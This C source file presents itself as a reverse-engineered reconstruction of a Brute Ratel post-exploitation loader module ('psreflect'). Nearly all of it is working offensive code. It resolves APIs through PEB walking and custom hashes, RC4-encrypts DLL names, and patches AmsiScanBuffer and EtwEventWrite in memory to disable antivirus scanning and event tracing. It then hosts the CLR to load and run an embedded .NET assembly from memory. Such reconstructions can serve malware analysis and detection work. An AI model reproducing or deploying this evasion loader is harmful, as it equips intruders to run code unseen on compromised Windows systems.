/*
 * psreflect.c - source-level reconstruction of xmodlib modules
 *   18_psreflect_x86.bin / 19_psreflect_x64.bin
 *
 * Native loader recovered from the x86/x64 PEs.  The original is built with
 * MinGW-w64 as a DLL (DllMain entry).  Brute Ratel maps the module and calls
 * its entry point with lpReserved pointing to:
 *     struct ps_args { void *allocation_base; char *command; }
 * The loader copies command, frees both allocation blocks, and runs the
 * embedded .NET assembly `psreform.dll` (preserved byte-for-byte in
 * embedded/psreform.dll and linked in as g_psreform_blob).
 *
 * Execution flow:
 *  - resolves ntdll/kernel32/oleaut32/mscoree functions by the original
 *    custom 32-bit hashes (hash = byte + ((2049*h)|0x2800000)),
 *  - patches AmsiScanBuffer and EtwEventWrite through NtProtectVirtualMemory,
 *  - creates a byte SAFEARRAY containing the embedded psreform.dll,
 *  - starts CLR v2 (CorBindToRuntime) or falls back to CLR v4
 *    (CLRCreateInstance -> ICLRMetaHost -> ICLRRuntimeInfo -> GetInterface),
 *  - obtains the default AppDomain, loads the assembly, gets
 *    Psreform.Psreform, calls static IPReform(string) through
 *    _Type::InvokeMember and prints the returned BSTR,
 *  - releases all COM interfaces and unloads the default domain.
 */
#include <windows.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <wchar.h>

/* ------------------------------------------------------------------------- */
/* Constants and COM helpers recovered from the two PEs.                     */
/* ------------------------------------------------------------------------- */
typedef struct ps_args_recovered {
    void *allocation_base;
    char *command;
} ps_args_recovered_t;

typedef struct {
    USHORT vt;
    USHORT wReserved1;
    USHORT wReserved2;
    USHORT wReserved3;
#ifdef _WIN64
    uint64_t data[2];
#else
    uint64_t data[1];
#endif
} ps_variant_t;

typedef struct {
    USHORT cDims;
    USHORT fFeatures;
    ULONG cbElements;
    ULONG cLocks;
    PVOID pvData;
} ps_safearray_t;

static void *ps_safearray_data(void *sa) {
    return *(void **)((unsigned char *)sa + (sizeof(void *) == 8 ? 0x10 : 0x0c));
}

/* GUIDs from .data 0x68A45034..0x68A45093 (same values in x64). */
static GUID g_CLSID_CLRMetaHost =
    {0x9280188D,0x0E8E,0x4867,{0xB3,0x0C,0x7F,0xA8,0x38,0x84,0xE8,0xDE}};
static GUID g_IID_ICLRMetaHost =
    {0xD332DB9E,0xB9B3,0x4125,{0x82,0x07,0xA1,0x48,0x84,0xF5,0x32,0x16}};
static GUID g_IID_ICLRRuntimeInfo =
    {0xBD39D1D2,0xBA2F,0x486A,{0x89,0xB0,0xB4,0xB0,0xCB,0x46,0x68,0x91}};
static GUID g_CLSID_CorRuntimeHost =
    {0xCB2F6723,0xAB3A,0x11D2,{0x9C,0x40,0x00,0xC0,0x4F,0xA3,0x0A,0x3E}};
static GUID g_IID_ICorRuntimeHost =
    {0xCB2F6722,0xAB3A,0x11D2,{0x9C,0x40,0x00,0xC0,0x4F,0xA3,0x0A,0x3E}};
static GUID g_IID__AppDomain =
    {0x05F696DC,0x2B29,0x3663,{0xAD,0x8B,0xC4,0x38,0x9C,0xF2,0xA7,0x13}};

typedef struct { USHORT Length, MaximumLength; char *Buffer; } ps_ansi_string_t;
typedef struct { USHORT Length, MaximumLength; wchar_t *Buffer; } ps_unicode_string_t;

/* Resolved API pointers (equivalent to the globals at 0x68A493A4..). */
static NTSTATUS (WINAPI *pNtProtectVirtualMemory)(HANDLE, PVOID *, PSIZE_T, ULONG, PULONG);
static NTSTATUS (WINAPI *pNtCreateEvent)(PHANDLE, ACCESS_MASK, void *, ULONG, BOOLEAN);
static NTSTATUS (WINAPI *pRtlRegisterWait)(PHANDLE, HANDLE, PVOID, PVOID, ULONG, ULONG);
static NTSTATUS (WINAPI *pRtlDeregisterWaitEx)(HANDLE, HANDLE);
static NTSTATUS (WINAPI *pNtClose)(HANDLE);
static HMODULE (WINAPI *pLoadLibraryA)(LPCSTR);
static DWORD (WINAPI *pWaitForSingleObject)(HANDLE, DWORD);
static DWORD (WINAPI *pGetFileAttributesW)(LPCWSTR);
static NTSTATUS (WINAPI *pLdrGetProcedureAddress)(HMODULE, ps_ansi_string_t *, WORD, PVOID *);

static BSTR (WINAPI *pSysAllocString)(const wchar_t *);
static void (WINAPI *pSysFreeString)(BSTR);
static void (WINAPI *pVariantInit)(ps_variant_t *);
static void *(WINAPI *pSafeArrayCreate)(USHORT, ULONG, SAFEARRAYBOUND *);
static void *(WINAPI *pSafeArrayCreateVector)(USHORT, LONG, ULONG);
static HRESULT (WINAPI *pSafeArrayPutElement)(void *, LONG *, void *);
static HRESULT (WINAPI *pSafeArrayDestroy)(void *);
static HRESULT (WINAPI *pSafeArrayLock)(void *);
static HRESULT (WINAPI *pSafeArrayUnlock)(void *);

/* ------------------------------------------------------------------------- */
/* Custom hash functions.                                                    */
/* ------------------------------------------------------------------------- */
static uint32_t hash_export_name(const char *name) {
    uint32_t h = 0;
    const signed char *p = (const signed char *)name;
    while (*p) {
        h = h * 0x801u;
        h |= 0x2800000u;
        h += (uint32_t)(int32_t)*p++;
    }
    return h;
}

static uint32_t hash_module_name_bytes(const unsigned char *buf, unsigned len) {
    uint32_t h = 0;
    unsigned i;
    for (i = 0; i < len; ++i) {
        unsigned char c = buf[i];
        h *= 0x801u;
        h |= 0x2800000u;
        h += c;
        if (c > 0x60u) h -= 0x20u;
    }
    return h;
}

/* ------------------------------------------------------------------------- */
/* PEB module lookup and export resolution.                                  */
/* ------------------------------------------------------------------------- */
#ifdef _WIN64
#define PEB_LDR_OFF   0x18u
#define LDR_INLOAD    0x10u
#define ENTRY_DLLBASE 0x30u
#define ENTRY_NAME_LEN 0x58u
#define ENTRY_NAME_BUF 0x60u
#define EXPORT_RVA_OFF 0x88u
#define EXPORT_SIZE_OFF 0x8cu
#else
#define PEB_LDR_OFF   0x0cu
#define LDR_INLOAD    0x0cu
#define ENTRY_DLLBASE 0x18u
#define ENTRY_NAME_LEN 0x2cu
#define ENTRY_NAME_BUF 0x30u
#define EXPORT_RVA_OFF 0x78u
#define EXPORT_SIZE_OFF 0x7cu
#endif

static unsigned char *ps_get_peb(void) {
#ifdef _WIN64
    unsigned char *p;
    __asm__ __volatile__("movq %%gs:0x60, %0" : "=r"(p));
    return p;
#else
    unsigned char *p;
    __asm__ __volatile__("movl %%fs:0x30, %0" : "=r"(p));
    return p;
#endif
}

static HMODULE find_module_by_hash(uint32_t hash) {
    unsigned char *ldr = *(unsigned char **)(ps_get_peb() + PEB_LDR_OFF);
    unsigned char *entry;
    if (!ldr) return 0;
    entry = *(unsigned char **)(ldr + LDR_INLOAD);
    while (entry) {
        HMODULE base = *(HMODULE *)(entry + ENTRY_DLLBASE);
        unsigned short len = *(unsigned short *)(entry + ENTRY_NAME_LEN);
        unsigned char *buf = *(unsigned char **)(entry + ENTRY_NAME_BUF);
        if (!base || !buf) return 0;
        if (hash_module_name_bytes(buf, len) == hash) return base;
        entry = *(unsigned char **)entry;
    }
    return 0;
}

static char ps_tolower_ascii(char c) {
    if ((unsigned char)c > 0x60u) c = (char)((unsigned char)c - 0x20u);
    return c;
}

static int ps_name_equal(const char *a, const char *b) {
    char la[100], lb[124];
    size_t i, na, nb;
    if (!a || !b) return 0;
    na = strlen(a); nb = strlen(b);
    if (na > 99) na = 99;
    if (nb > 123) nb = 123;
    for (i = 0; i < na; ++i) la[i] = ps_tolower_ascii(a[i]);
    for (i = 0; i < nb; ++i) lb[i] = ps_tolower_ascii(b[i]);
    la[na] = lb[nb] = 0;
    if (strcmp(la, lb) == 0) return 1;
    if (strstr(la, lb) != 0) return 1;
    if (strstr(lb, la) != 0) return 1;
    return 0;
}

static HMODULE find_module_by_name(const char *name) {
    unsigned char *ldr = *(unsigned char **)(ps_get_peb() + PEB_LDR_OFF);
    unsigned char *entry;
    if (!ldr) return 0;
    entry = *(unsigned char **)(ldr + LDR_INLOAD);
    while (entry) {
        HMODULE base = *(HMODULE *)(entry + ENTRY_DLLBASE);
        unsigned short len = *(unsigned short *)(entry + ENTRY_NAME_LEN);
        unsigned char *buf = *(unsigned char **)(entry + ENTRY_NAME_BUF);
        char ansi[128];
        unsigned i, n;
        if (!base || !buf) return 0;
        n = len / 2;
        if (n > 127) n = 127;
        for (i = 0; i < n; ++i) ansi[i] = (char)buf[2 * i];
        ansi[n] = 0;
        if (ps_name_equal(ansi, name)) return base;
        entry = *(unsigned char **)entry;
    }
    return 0;
}

static void *resolve_export_hash(uint32_t hash, HMODULE mod) {
    unsigned char *base = (unsigned char *)mod;
    uint32_t pe, exp_rva, exp_size, n_names;
    unsigned char *exp;
    uint32_t *funcs, *names;
    unsigned short *ords;
    uint32_t i;
    if (!base || *(unsigned short *)base != 0x5A4D) return 0;
    pe = *(uint32_t *)(base + 0x3c);
    if (*(uint32_t *)(base + pe) != 0x4550u) return 0;
    exp_rva = *(uint32_t *)(base + pe + EXPORT_RVA_OFF);
    exp_size = *(uint32_t *)(base + pe + EXPORT_SIZE_OFF);
    if (!exp_rva) return 0;
    exp = base + exp_rva;
    n_names = *(uint32_t *)(exp + 0x18);
    funcs = (uint32_t *)(base + *(uint32_t *)(exp + 0x1c));
    names = (uint32_t *)(base + *(uint32_t *)(exp + 0x20));
    ords = (unsigned short *)(base + *(uint32_t *)(exp + 0x24));
    for (i = 0; i < n_names; ++i) {
        char *ename = (char *)(base + names[i]);
        if (hash_export_name(ename) == hash) {
            uint32_t ord = ords[i];
            uint32_t rva = funcs[ord];
            if (rva <= exp_rva || rva >= exp_rva + exp_size) return base + rva;
            {
                ps_ansi_string_t as;
                void *out = 0;
                char *fwd = (char *)(base + rva);
                size_t flen = strlen(fwd);
                as.Length = (USHORT)flen;
                as.MaximumLength = (USHORT)(flen + 1);
                as.Buffer = fwd;
                if (pLdrGetProcedureAddress)
                    pLdrGetProcedureAddress(mod, &as, 0, &out);
                return out;
            }
        }
    }
    return 0;
}

/* Original sub_68A43524: find a module; if absent load it asynchronously via
 * NtCreateEvent/RtlRegisterWait(LoadLibraryA) and wait up to 50*256 ms. */
static HMODULE load_module_wait(const char *name) {
    HMODULE mod = find_module_by_name(name);
    HANDLE event = 0, wait = 0;
    int tries;
    if (mod) return mod;
    if (pNtCreateEvent)
        pNtCreateEvent(&event, EVENT_ALL_ACCESS, 0, 0, FALSE);
    if (pRtlRegisterWait && pLoadLibraryA)
        pRtlRegisterWait((PHANDLE)&wait, event, (PVOID)pLoadLibraryA,
                         (PVOID)name, 0, 0xC);
    tries = 0;
    for (;;) {
        if (pWaitForSingleObject) pWaitForSingleObject(event, 0x100);
        mod = find_module_by_name(name);
        if (mod) break;
        if (tries == 0x32) break;
        ++tries;
    }
    if (pNtClose) {
        if (event) pNtClose(event);
        if (wait) pNtClose(wait);
    }
    return mod;
}

/* ------------------------------------------------------------------------- */
/* API table initialization (sub_68A43308 / sub_68A43610).                   */
/* ------------------------------------------------------------------------- */
static HMODULE g_ntdll, g_kernel32, g_oleaut32;
static uint32_t g_ntdll_hash = 0xceba2288u;   /* ntdll.dll */
static uint32_t g_kernel_hash = 0x0afa5330u;  /* kernel32.dll */

static void init_native_apis(void) {
    g_ntdll = find_module_by_hash(g_ntdll_hash);
    pLdrGetProcedureAddress = (NTSTATUS (WINAPI *)(HMODULE, ps_ansi_string_t *, WORD, PVOID *))
        resolve_export_hash(0x2a87a8b1u, g_ntdll); /* LdrGetProcedureAddress */
    pNtCreateEvent = (NTSTATUS (WINAPI *)(PHANDLE, ACCESS_MASK, void *, ULONG, BOOLEAN))
        resolve_export_hash(0x8fab9518u, g_ntdll); /* NtCreateEvent */
    pRtlRegisterWait = (NTSTATUS (WINAPI *)(PHANDLE, HANDLE, PVOID, PVOID, ULONG, ULONG))
        resolve_export_hash(0x92ccee0cu, g_ntdll); /* RtlRegisterWait */
    pRtlDeregisterWaitEx = (NTSTATUS (WINAPI *)(HANDLE, HANDLE))
        resolve_export_hash(0x7fdc0792u, g_ntdll); /* RtlDeregisterWaitEx */
    pNtClose = (NTSTATUS (WINAPI *)(HANDLE))
        resolve_export_hash(0x1ffdcab8u, g_ntdll); /* NtClose */
    pNtProtectVirtualMemory = (NTSTATUS (WINAPI *)(HANDLE, PVOID *, PSIZE_T, ULONG, PULONG))
        resolve_export_hash(0x2ae6c903u, g_ntdll); /* NtProtectVirtualMemory */

    g_kernel32 = find_module_by_hash(g_kernel_hash);
    pLoadLibraryA = (HMODULE (WINAPI *)(LPCSTR))
        resolve_export_hash(0x4b86fc96u, g_kernel32); /* LoadLibraryA */
    pWaitForSingleObject = (DWORD (WINAPI *)(HANDLE, DWORD))
        resolve_export_hash(0x66d25f75u, g_kernel32); /* WaitForSingleObject */
    pGetFileAttributesW = (DWORD (WINAPI *)(LPCWSTR))
        resolve_export_hash(0xf6d4671eu, g_kernel32); /* GetFileAttributesW */
}

static void init_dotnet_apis(void) {
    static const unsigned char enc_oleaut[9] =
        {0x2f,0x78,0x59,0x7a,0xbe,0x28,0x6b,0x1b,0x00};
    static const unsigned char default_key[16] = "{-l,\" +r3/#~&;v_";
    unsigned char name[9];
    unsigned char s[256];
    int i, j = 0, x = 0, y = 0;
    for (i = 0; i < 256; ++i) s[i] = (unsigned char)i;
    for (i = 0; i < 256; ++i) {
        unsigned char t;
        j = (j + s[i] + default_key[i % 16]) & 255;
        t = s[i]; s[i] = s[j]; s[j] = t;
    }
    for (i = 0; i < 9; ++i) {
        unsigned char t;
        x = (x + 1) & 255;
        y = (y + s[x]) & 255;
        t = s[x]; s[x] = s[y]; s[y] = t;
        name[i] = enc_oleaut[i] ^ s[(s[x] + s[y]) & 255];
    }
    name[8] = 0;
    g_oleaut32 = pLoadLibraryA ? pLoadLibraryA((const char *)name) : 0;

    pSysAllocString = (BSTR (WINAPI *)(const wchar_t *))
        resolve_export_hash(0x97df55a1u, g_oleaut32); /* SysAllocString */
    pVariantInit = (void (WINAPI *)(ps_variant_t *))
        resolve_export_hash(0x07ec8469u, g_oleaut32); /* VariantInit */
    pSafeArrayCreateVector = (void *(WINAPI *)(USHORT, LONG, ULONG))
        resolve_export_hash(0x7e82d045u, g_oleaut32); /* SafeArrayCreateVector */
    pSafeArrayPutElement = (HRESULT (WINAPI *)(void *, LONG *, void *))
        resolve_export_hash(0x7f8cc781u, g_oleaut32); /* SafeArrayPutElement */
    pSafeArrayDestroy = (HRESULT (WINAPI *)(void *))
        resolve_export_hash(0x3bedce68u, g_oleaut32); /* SafeArrayDestroy */
    pSysFreeString = (void (WINAPI *)(BSTR))
        resolve_export_hash(0x03b60d38u, g_oleaut32); /* SysFreeString */
    pSafeArrayCreate = (void *(WINAPI *)(USHORT, ULONG, SAFEARRAYBOUND *))
        resolve_export_hash(0x4bfd5dd2u, g_oleaut32); /* SafeArrayCreate */
    pSafeArrayLock = (HRESULT (WINAPI *)(void *))
        resolve_export_hash(0x6feac507u, g_oleaut32); /* SafeArrayLock */
    pSafeArrayUnlock = (HRESULT (WINAPI *)(void *))
        resolve_export_hash(0x7bc0adeau, g_oleaut32); /* SafeArrayUnlock */
}

/* ------------------------------------------------------------------------- */
/* AMSI/ETW patches (sub_68A43AC0 / sub_68A43BD4).                           */
/* ------------------------------------------------------------------------- */
static int patch_bytes(void *addr, const unsigned char *src, SIZE_T n) {
    SIZE_T size = 10;
    ULONG old = 0;
    void *base = addr;
    if (!addr || !pNtProtectVirtualMemory) return 0;
    if (pNtProtectVirtualMemory((HANDLE)-1, &base, &size, PAGE_READWRITE, &old) != 0)
        return 0;
    memcpy(addr, src, n);
    pNtProtectVirtualMemory((HANDLE)-1, &base, &size, old, &old);
    return 1;
}

static int patch_amsi(void) {
    HMODULE amsi = load_module_wait("amsi.dll");
    void *fn;
    if (!amsi) {
        wprintf(L"[+] AMSI not loaded\n");
        return 0;
    }
    fn = resolve_export_hash(0xcbd19d69u, amsi); /* AmsiScanBuffer */
    if (!fn) return 0;
    {
        static const unsigned char p[6] = {0xb8,0x57,0x00,0x07,0x80,0xc3};
        return patch_bytes(fn, p, 6);
    }
}

static int patch_etw(void) {
    void *fn = resolve_export_hash(0x62b4753du, g_ntdll); /* EtwEventWrite */
    static const unsigned char p[4] = {0xc2,0x14,0x00,0x00};
    if (!fn) return 0;
    return patch_bytes(fn, p, 4);
}

/* ------------------------------------------------------------------------- */
/* CLR runtime discovery (sub_68A42FD4 / sub_68A42F68 / sub_68A42E8C).      */
/* ------------------------------------------------------------------------- */
static int check_v2_dir(void) {
#ifdef _WIN64
    static const wchar_t path[] = L"C:\\Windows\\Microsoft.NET\\Framework64\\v2.0.50727";
#else
    static const wchar_t path[] = L"C:\\Windows\\Microsoft.NET\\Framework\\v2.0.50727";
#endif
    DWORD attr;
    if (!pGetFileAttributesW) return 0;
    attr = pGetFileAttributesW(path);
    if (attr == 0xffffffffu) return 0;
    return (attr & FILE_ATTRIBUTE_DIRECTORY) != 0;
}

static int get_v2_host(HMODULE mscoree, void **out_host) {
    void *fn = resolve_export_hash(0xbeab2e48u, mscoree); /* CorBindToRuntime */
    if (!fn || !check_v2_dir()) return 0;
    return ((HRESULT (WINAPI *)(LPCWSTR, LPCWSTR, REFCLSID, REFIID, LPVOID *))fn)(
        L"v2.0.50727", L"wks", &g_CLSID_CorRuntimeHost,
        &g_IID_ICorRuntimeHost, out_host) >= 0;
}

static int get_v4_host(HMODULE mscoree, void **out_host) {
    void *fn = resolve_export_hash(0x4e82066au, mscoree); /* CLRCreateInstance */
    void *meta = 0, *info = 0;
    BOOL loadable = FALSE;
    HRESULT hr;
    if (!fn) return 0;
    hr = ((HRESULT (WINAPI *)(REFCLSID, REFIID, LPVOID *))fn)(
        &g_CLSID_CLRMetaHost, &g_IID_ICLRMetaHost, &meta);
    if (hr < 0 || !meta) { printf("Err: 0x%lx\n", (unsigned long)hr); return 0; }
    hr = ((HRESULT (WINAPI *)(void *, LPCWSTR, REFIID, void **))
          (*(void ***)meta)[3])(meta, L"v4.0.30319", &g_IID_ICLRRuntimeInfo, &info);
    if (hr < 0 || !info) { printf("Err: 0x%lx\n", (unsigned long)hr); return 0; }
    hr = ((HRESULT (WINAPI *)(void *, BOOL *))
          (*(void ***)info)[10])(info, &loadable);
    if (hr < 0) { printf("Err: 0x%lx\n", (unsigned long)hr); return 0; }
    if (loadable) {
        hr = ((HRESULT (WINAPI *)(void *, REFCLSID, REFIID, void **))
              (*(void ***)info)[9])(info, &g_CLSID_CorRuntimeHost,
                                    &g_IID_ICorRuntimeHost, out_host);
        if (hr >= 0) return 1;
        printf("Err: 0x%lx\n", (unsigned long)hr);
    }
    return 0;
}

static int get_clr_host(void **out_host) {
    static const unsigned char enc_mscoree[7] =
        {0x2d,0x67,0x5f,0x74,0xb9,0x39,0x3d};
    HMODULE mscoree;
    char name[8];
    unsigned char s[256];
    int i, j = 0, x = 0, y = 0;
    for (i = 0; i < 256; ++i) s[i] = (unsigned char)i;
    for (i = 0; i < 256; ++i) {
        unsigned char t;
        j = (j + s[i] + "{-l,\" +r3/#~&;v_"[i % 16]) & 255;
        t = s[i]; s[i] = s[j]; s[j] = t;
    }
    for (i = 0; i < 7; ++i) {
        unsigned char t;
        x = (x + 1) & 255;
        y = (y + s[x]) & 255;
        t = s[x]; s[x] = s[y]; s[y] = t;
        name[i] = enc_mscoree[i] ^ s[(s[x] + s[y]) & 255];
    }
    name[7] = 0;
    mscoree = pLoadLibraryA ? pLoadLibraryA(name) : 0;
    if (!mscoree) return 0;
    if (get_v2_host(mscoree, out_host)) {
        wprintf(L"[+] Using runtime v2.0.50727\n");
        return 1;
    }
    if (get_v4_host(mscoree, out_host)) {
        wprintf(L"[+] Using runtime v4.0.30319\n");
        return 1;
    }
    return 0;
}

/* ------------------------------------------------------------------------- */
/* Invoke Psreform.Psreform.IPReform(string) (sub_68A426E4).                 */
/* ------------------------------------------------------------------------- */
static void invoke_reform(void *type_obj, const wchar_t *method_name,
                          const wchar_t *cmd_wide) {
    BSTR bstr_method = pSysAllocString(method_name);
    ps_variant_t arg_variant, result_variant, target_variant;
    LONG idx = 0;
    void *sa_args;
    HRESULT hr;
    pVariantInit(&arg_variant);
    arg_variant.vt = 8; /* VT_BSTR */
    *(BSTR *)((unsigned char *)&arg_variant + 8) = pSysAllocString(cmd_wide);

    pVariantInit(&result_variant);
    pVariantInit(&target_variant);

    sa_args = pSafeArrayCreateVector(12 /* VT_VARIANT */, 0, 1);
    pSafeArrayPutElement(sa_args, &idx, &arg_variant);

    hr = ((HRESULT (WINAPI *)(void *, BSTR, int, void *,
                              ps_variant_t, void *, ps_variant_t *))
          (*(void ***)type_obj)[57])(
        type_obj, bstr_method, 0x118 /* InvokeMethod|Public|Static */,
        0, target_variant, sa_args, &result_variant);
    if (hr >= 0) {
        BSTR out = *(BSTR *)((unsigned char *)&result_variant + 8);
        if (out) wprintf(L"%ls", out);
    }
    if (pSafeArrayDestroy) pSafeArrayDestroy(sa_args);
    if (bstr_method && pSysFreeString) pSysFreeString(bstr_method);
    {
        BSTR arg = *(BSTR *)((unsigned char *)&arg_variant + 8);
        if (arg && pSysFreeString) pSysFreeString(arg);
    }
    if (hr < 0) wprintf(L"[-] E: %lx\n", (unsigned long)hr);
}

/* ------------------------------------------------------------------------- */
/* Main loader logic (sub_68A43610).                                         */
/* ------------------------------------------------------------------------- */
extern const unsigned char g_psreform_blob[];
extern const unsigned int g_psreform_blob_size;

static void psreform_main(const char *command) {
    init_native_apis();
    init_dotnet_apis();
    if (patch_amsi()) wprintf(L"[+] Patched AMSI\n");
    else wprintf(L"[-] Unable to patch AMSI\n");
    if (patch_etw()) wprintf(L"[+] Patched EtwEventWrite\n");
    else wprintf(L"[-] Unable to patch EtwEventWrite\n");

    {
        size_t len = strlen(command);
        wchar_t *wide = (wchar_t *)calloc(len + 1, 2);
        SAFEARRAYBOUND bound;
        void *sa_bytes;
        BSTR type_name;
        void *host = 0, *default_domain = 0, *app_domain = 0;
        void *assembly = 0, *type_obj = 0;
        HRESULT hr = S_OK;

        swprintf_s(wide, len + 1, L"%S", command);

        bound.cElements = g_psreform_blob_size;
        bound.lLbound = 0;
        sa_bytes = pSafeArrayCreate(17 /* VT_UI1 */, 1, &bound);
        pSafeArrayLock(sa_bytes);
        memcpy(ps_safearray_data(sa_bytes), g_psreform_blob, g_psreform_blob_size);
        pSafeArrayUnlock(sa_bytes);

        type_name = pSysAllocString(L"Psreform.Psreform");
        if (!get_clr_host(&host)) {
            wprintf(L"[-] E: Unable to load runtime\n");
        } else {
            hr = ((HRESULT (WINAPI *)(void *))(*(void ***)host)[10])(host); /* Start */
            if (hr >= 0)
                hr = ((HRESULT (WINAPI *)(void *, void **))(*(void ***)host)[13])
                         (host, &default_domain); /* GetDefaultDomain */
            if (hr >= 0)
                hr = ((HRESULT (WINAPI *)(void *, REFIID, void **))(*(void ***)default_domain)[0])
                         (default_domain, &g_IID__AppDomain, &app_domain);
            if (hr >= 0)
                hr = ((HRESULT (WINAPI *)(void *, void *, void **))(*(void ***)app_domain)[45])
                         (app_domain, sa_bytes, &assembly); /* Load(byte[]) */
            if (hr >= 0)
                hr = ((HRESULT (WINAPI *)(void *, BSTR, void **))(*(void ***)assembly)[17])
                         (assembly, type_name, &type_obj); /* GetType(BSTR) */
            if (hr >= 0 && type_obj)
                invoke_reform(type_obj, L"IPReform", wide);
            else
                wprintf(L"[-] E: 0x%lx\n", (unsigned long)hr);
        }
        pSafeArrayDestroy(sa_bytes);
        if (type_name) pSysFreeString(type_name);
        free(wide);
        if (host) {
            if (default_domain)
                ((HRESULT (WINAPI *)(void *, void *))(*(void ***)host)[20])
                    (host, default_domain); /* UnloadDomain */
            ((ULONG (WINAPI *)(void *))(*(void ***)host)[2])(host); /* Release */
        }
        if (default_domain)
            ((ULONG (WINAPI *)(void *))(*(void ***)default_domain)[2])(default_domain);
        if (app_domain)
            ((ULONG (WINAPI *)(void *))(*(void ***)app_domain)[2])(app_domain);
        if (assembly)
            ((ULONG (WINAPI *)(void *))(*(void ***)assembly)[2])(assembly);
        if (type_obj)
            ((ULONG (WINAPI *)(void *))(*(void ***)type_obj)[2])(type_obj);
    }
}

/* ------------------------------------------------------------------------- */
/* DllMain (original sub_68A42510).                                          */
/* ------------------------------------------------------------------------- */
BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved) {
    (void)hinst;
    if (reason == DLL_PROCESS_ATTACH) {
        if (reserved) {
            ps_args_recovered_t *args = (ps_args_recovered_t *)reserved;
            if (args->command) {
                size_t count = strlen(args->command) + 1;
                char *copy = (char *)calloc(count, 1);
                snprintf(copy, count, "%s", args->command);
                VirtualFree(args->command, 0, MEM_RELEASE);
                VirtualFree(args->allocation_base, 0, MEM_RELEASE);
                psreform_main(copy);
                fflush(stdout);
                free(copy);
            }
        }
        ExitProcess(0);
    }
    return TRUE;
}
